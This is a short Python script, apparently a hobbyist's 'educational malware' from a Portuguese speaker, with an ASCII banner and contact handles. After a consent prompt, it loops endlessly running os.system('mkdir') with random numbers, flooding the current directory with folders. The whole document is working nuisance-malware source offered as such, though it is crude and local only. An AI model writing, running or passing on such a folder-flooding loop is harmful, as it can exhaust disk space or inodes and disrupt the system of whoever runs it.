import os
import random
os.system("cls")
print("""

███╗   ███╗██╗  ██╗██╗    ██╗ █████╗ ██████╗ ███████╗
████╗ ████║██║ ██╔╝██║    ██║██╔══██╗██╔══██╗██╔════╝
██╔████╔██║█████╔╝ ██║ █╗ ██║███████║██████╔╝█████╗  
██║╚██╔╝██║██╔═██╗ ██║███╗██║██╔══██║██╔══██╗██╔══╝  
██║ ╚═╝ ██║██║  ██╗╚███╔███╔╝██║  ██║██║  ██║███████╗
╚═╝     ╚═╝╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝
                                                     
Desenvolvido by >> Iboy
Telegram >> @iboynerd
Discord >> Iboy #3048
Malware para fins educacionais.
	""")

decisao = str(input("Esse Malware irá criar varias pastas. S/N: "))
if decisao=='s':
	while True:
	    ran = random.randint(10,10000)
	    os.system(f"mkdir {ran}")
else:
	os.system("cls")
	print("goodbye amigo")
	exit()
	



